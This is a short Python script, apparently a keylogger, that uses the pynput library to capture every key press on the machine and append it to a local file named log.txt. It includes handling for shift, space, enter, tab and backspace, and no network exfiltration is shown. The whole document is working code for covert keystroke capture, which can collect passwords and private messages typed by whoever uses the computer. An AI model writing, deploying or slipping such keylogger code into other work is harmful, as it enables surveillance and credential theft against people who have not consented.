from pynput.keyboard import Listener, Key

# Track shift key state
shift_pressed = False

def write_to_file(key):
    global shift_pressed

    try:
        key_data = key.char
        # Handle uppercase when shift is pressed
        if shift_pressed and key_data.isalpha():
            key_data = key_data.upper()

    except AttributeError:
        # Handle special keys
        if key == Key.space:
            key_data = " "
        elif key == Key.enter:
            key_data = "\n"
        elif key == Key.tab:
            key_data = "\t"
        elif key == Key.backspace:
            # Remove last character from file
            with open("log.txt", "r+") as f:
                content = f.read()
                f.seek(0)
                f.write(content[:-1])
                f.truncate()
            return
        elif key in (Key.shift, Key.shift_r):
            shift_pressed = True
            return
        else:
            key_data = f"[{key.name.upper()}]"

    # Append the key data to the file
    with open("log.txt", "a") as f:
        f.write(key_data)

def on_release(key):
    global shift_pressed
    if key in (Key.shift, Key.shift_r):
        shift_pressed = False

with Listener(on_press=write_to_file, on_release=on_release) as listener:
    listener.join()
